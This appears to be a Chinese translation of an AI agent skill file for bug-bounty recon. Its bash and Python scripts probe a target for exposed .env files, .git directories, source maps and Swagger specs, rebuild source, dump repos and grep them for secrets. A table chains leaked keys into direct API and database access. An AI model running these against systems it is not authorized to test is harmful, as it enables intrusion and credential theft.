---
name: hunt-source-leak
description: Hunt source code and build artifact leakage — JavaScript source maps (.js.map) reconstructing TypeScript/ES6 source, Swagger/OpenAPI JSON endpoint discovery, .env/.git exposure, webpack chunks with hardcoded secrets, robots.txt/security.txt recon, build-info files, asset-manifest.json API route discovery, .DS_Store file listing. Use at the START of every recon session — these findings often unlock the entire attack surface.
sources: hackerone_public, offensive_research
report_count: 7
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-source-leak/SKILL.md](../../../../skills/hunt-source-leak/SKILL.md)

# HUNT-SOURCE-LEAK — 源码与构建产物泄露

## 高价值目标

源映射（source map）暴露 TypeScript 源码 = 看到所有 API 路由、认证逻辑、密钥。Swagger/OpenAPI JSON = 完整的 API 表面映射。

**价值最高的发现项：**

- **`.js.map` 源映射**——重建完整的 TypeScript/ES6 源码 → 发现硬编码 API 密钥、内部端点、认证逻辑绕过
- **`swagger.json` / `openapi.json`**——完整的 REST API 规范，包含所有端点、参数、认证方案和内部路由名
- **`.env` / `.env.production`**——明文形式的 APP_KEY、DB_PASSWORD、API_KEY、SECRET_KEY
- **`.git/` 暴露**——`git clone` 整个源码历史 → 所有历史上的硬编码密钥
- **`asset-manifest.json` / `_next/static/`**——所有 JS bundle 路径 → 系统化发现源映射
- **`build-info` / `info.json`**——git 提交哈希、构建时间戳、依赖版本 → 有针对性地筛选 CVE

---

## 阶段 1——快速收获（优先运行）

```bash
# These 10 requests take <30 seconds and often yield Critical findings
for PATH in \
  "/.env" \
  "/.env.production" \
  "/.env.local" \
  "/.git/HEAD" \
  "/swagger.json" \
  "/api/swagger.json" \
  "/v1/swagger.json" \
  "/openapi.json" \
  "/api/openapi.json" \
  "/api-docs"; do
  STATUS=$(curl -s -o /tmp/sl_test -w "%{http_code}" "https://$TARGET$PATH")
  if [ "$STATUS" = "200" ]; then
    echo "[+] HIT: https://$TARGET$PATH"
    head -5 /tmp/sl_test
    echo "---"
  fi
done
```

---

## 阶段 2——源映射发现

> **在测试前、以及在重新验证前，都必须先解析出当前的构建哈希。** bundle
> 文件名带有内容哈希，因此每次部署都会轮换。昨天记录的 `.map` URL 今天可能
> 返回 404，而该映射仍以新名称完整暴露。**旧 URL 返回 404 并不代表已修复**——
> 这只是新的构建。
>
> ```bash
> # ALWAYS derive the hash live, never reuse a recorded URL
> HASH=$(curl -s "https://$TARGET/" | grep -oE 'main\.[a-f0-9]+\.js' | head -1)
> curl -s -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' \
>   "https://$TARGET/static/js/${HASH}.map"
> ```
>
> **来自一次授权评估项目的教训。** 在一个大型生产映射中发现了
> `main.<hashA>.js.map`。重新验证时，该 URL 返回了一个很小的 HTML
> 软 404，该发现项差点被以“已修复”关闭。实际上 bundle 已轮换为
> `main.<hashB>.js`——而映射仍发布在 `main.<hashB>.js.map`，
> 大小相同。什么都没有被修复。
>
> 在报告中要明确告诉客户这一点：**重新部署无法修复源映射暴露。**
> 只有 `GENERATE_SOURCEMAP=false`（或在部署时剥离 `.map`）
> 再加上 CDN 清除，才能关闭该问题。如果团队只是重新部署并复查旧链接，
> 就会错误地宣告胜利。
>
> 同样的规则适用于任何带内容哈希的产物：chunk 文件、CSS 映射、
> `asset-manifest.json` 以及预发布环境中的同类文件。

```bash
# Step 1: Get asset manifest to find all JS bundle paths
curl -s "https://$TARGET/asset-manifest.json" | python3 -m json.tool 2>/dev/null
curl -s "https://$TARGET/static/js/main.*.js" 2>/dev/null | head -3

# Next.js
BUILD_ID=$(curl -s https://$TARGET/ | grep -oP '"buildId":"\K[^"]+')
curl -s "https://$TARGET/_next/static/$BUILD_ID/_buildManifest.js" | head -5

# Step 2: For each JS bundle, check for source map reference at end of file
for JS_URL in $(curl -s https://$TARGET/ | grep -oP 'src="[^"]*\.js"' | sed 's/src="//;s/"//'); do
  LAST_LINE=$(curl -s "https://$TARGET$JS_URL" | tail -1)
  echo "$LAST_LINE" | grep -q "sourceMappingURL" && echo "[+] Source map: $JS_URL"
done

# Step 3: Download and reconstruct source from .map files
JS_URL="https://$TARGET/static/js/main.abc123.js"
MAP_URL="${JS_URL}.map"
curl -s "$MAP_URL" | python3 -c "
import sys, json, os
data = json.load(sys.stdin)
sources = data.get('sources', [])
contents = data.get('sourcesContent', [])
for i, (src, content) in enumerate(zip(sources, contents)):
    if content:
        path = '/tmp/sourcemap_extract/' + src.replace('../','').replace('./',''). replace('webpack://','')
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, 'w') as f:
            f.write(content)
        print(f'[+] Extracted: {src}')
"

# Step 4: Grep extracted source for secrets
grep -r "API_KEY\|SECRET\|PASSWORD\|TOKEN\|PRIVATE" /tmp/sourcemap_extract/ 2>/dev/null
grep -r "process\.env\." /tmp/sourcemap_extract/ 2>/dev/null | grep -v "NEXT_PUBLIC_" | head -20
grep -r "http://internal\|localhost\|127\.0\.0\.1\|10\.\|172\.\|192\.168" /tmp/sourcemap_extract/ 2>/dev/null | head -20
```

---

## 阶段 3——Swagger / OpenAPI 发现

```bash
# Common paths
SWAGGER_PATHS=(
  "/swagger.json" "/swagger.yaml" "/swagger/"
  "/api/swagger.json" "/api/swagger.yaml"
  "/v1/swagger.json" "/v2/swagger.json" "/v3/swagger.json"
  "/openapi.json" "/openapi.yaml"
  "/api/openapi.json" "/api-docs" "/api-docs.json"
  "/api/v1/swagger.json" "/api/v2/swagger.json"
  "/rest/swagger.json" "/rest/api-docs"
  "/.well-known/openapi.json"
  "/graphql/schema.json"
)

for PATH in "${SWAGGER_PATHS[@]}"; do
  STATUS=$(curl -s -o /tmp/swagger_test -w "%{http_code}" "https://$TARGET$PATH")
  if [ "$STATUS" = "200" ]; then
    echo "[+] Found: https://$TARGET$PATH"
    # Extract all API paths from swagger
    python3 -c "
import sys, json
try:
    d = json.load(open('/tmp/swagger_test'))
    paths = list(d.get('paths', {}).keys())
    print(f'Endpoints: {len(paths)}')
    print('\n'.join(sorted(paths)))
except: pass
" | head -50
  fi
done
```

---

## 阶段 4——.git 暴露

```bash
# Check if .git directory is accessible
curl -s "https://$TARGET/.git/HEAD" | grep -q "ref:" && echo "[+] .git exposed!"

# If exposed, reconstruct repo
# Tool: git-dumper
pip3 install git-dumper
git-dumper "https://$TARGET/.git/" /tmp/dumped-repo/

# Grep for secrets in all git history
cd /tmp/dumped-repo && \
  git log --all --oneline 2>/dev/null | head -20
  git grep -i "password\|secret\|api_key\|token" $(git rev-list --all) 2>/dev/null | head -30

# trufflehog on git history
trufflehog git file:///tmp/dumped-repo/ 2>/dev/null | head -50
```

---

## 阶段 5——被遗忘的文件与调试端点

```bash
# Build artifacts and debug files
DEBUG_PATHS=(
  "/build-info.json" "/build/build-info.json"
  "/info" "/actuator/info" "/api/info"
  "/version" "/api/version" "/_version"
  "/health" "/status" "/ping"
  "/robots.txt" "/security.txt" "/.well-known/security.txt"
  "/sitemap.xml" "/manifest.json" "/browserconfig.xml"
  "/crossdomain.xml" "/clientaccesspolicy.xml"
  "/phpinfo.php" "/info.php" "/test.php"
  "/server-status" "/server-info" "/.htaccess"
  "/web.config" "/applicationHost.config"
  "/WEB-INF/web.xml" "/META-INF/MANIFEST.MF"
  "/package.json" "/composer.json" "/Gemfile"
  "/Dockerfile" "/docker-compose.yml" "/.dockerenv"
)

for PATH in "${DEBUG_PATHS[@]}"; do
  STATUS=$(curl -s -o /tmp/debug_test -w "%{http_code}" "https://$TARGET$PATH")
  if [ "$STATUS" = "200" ]; then
    echo "[+] Found: https://$TARGET$PATH ($STATUS, $(wc -c < /tmp/debug_test) bytes)"
    head -3 /tmp/debug_test
    echo "---"
  fi
done
```

---

## 阶段 6——.DS_Store 文件列表

```bash
# .DS_Store files on macOS-deployed web servers reveal directory structure
curl -s "https://$TARGET/.DS_Store" | xxd | head -10

# Parse .DS_Store to extract filenames
pip3 install ds_store
python3 -c "
from ds_store import DSStore
with DSStore.open('/tmp/ds_store_test', 'r') as d:
    for entry in d:
        print(entry.filename)
"

# Recursive .DS_Store enumeration
# Tool: https://github.com/lijiejie/ds_store_exp
python3 ds_store_exp.py "https://$TARGET/"
```

---

## 阶段 7——webpack Chunk 分析

```bash
# Download and analyze webpack chunks for hardcoded values
# Find chunk files
curl -s https://$TARGET/ | grep -oP '"[^"]*\.chunk\.js"' | tr -d '"' | while read chunk; do
  echo "Analyzing: $chunk"
  curl -s "https://$TARGET$chunk" | \
    grep -oE '"(api_key|apiKey|secret|password|token|key)"\s*:\s*"[^"]+"' | head -5
done

# Also grep for internal hostnames
curl -s "https://$TARGET/static/js/main.*.js" | \
  grep -oE '"(https?://[^"]*internal[^"]*|http://[^"]*localhost[^"]*)"' | sort -u

# Check for Base64-encoded secrets
curl -s "https://$TARGET/static/js/main.*.js" | \
  grep -oP '"[A-Za-z0-9+/]{30,}={0,2}"' | while read b64; do
  DECODED=$(echo "$b64" | tr -d '"' | base64 -d 2>/dev/null)
  echo "$DECODED" | grep -iE "key|secret|password|token" && echo "  B64: $b64"
done
```

---

## 利用链表

| 源码泄露发现项           | 可串接至                    | 影响      |
| ------------------------ | --------------------------- | --------- |
| 含 API 密钥的源映射      | 直接使用密钥 → API 访问     | 高危/严重 |
| 含认证逻辑的源映射       | 找到认证绕过路由            | 严重      |
| Swagger → 内部端点       | 测试未公开的管理路由        | 高危      |
| .git 暴露                | 完整源码历史 → 所有历史密钥 | 严重      |
| 含 git 哈希的 build-info | 针对确切版本筛选 CVE        | 高危      |
| 含 DB_PASSWORD 的 .env   | 直接访问数据库              | 严重      |

---

## 工具

```bash
# git-dumper (reconstruct exposed .git)
pip3 install git-dumper
git-dumper "https://target.com/.git/" /tmp/repo/

# sourcemap-explorer (visualize what's in bundles)
npm install -g source-map-explorer
source-map-explorer main.js

# unwebpack-sourcemap (extract all source files)
npm install -g unwebpack-sourcemap

# trufflehog (secret scanning)
trufflehog filesystem /tmp/repo/
```

---

## 验证

✅ 源映射：重建出的 TypeScript 源码包含 API 端点或硬编码密钥
✅ Swagger：JSON 包含 UI 中不可见的内部端点
✅ .git 暴露：git-dumper 成功克隆仓库，历史中发现密钥
✅ .env 暴露：DATABASE_URL、API_KEY、SECRET_KEY 以明文可见

**严重性：**

- 含凭据的 .env：严重
- 历史中含密钥的 .git：严重
- 含密钥的源映射：高危
- 含内部路由的 Swagger：中危-高危
- 仅有 robots.txt：信息级
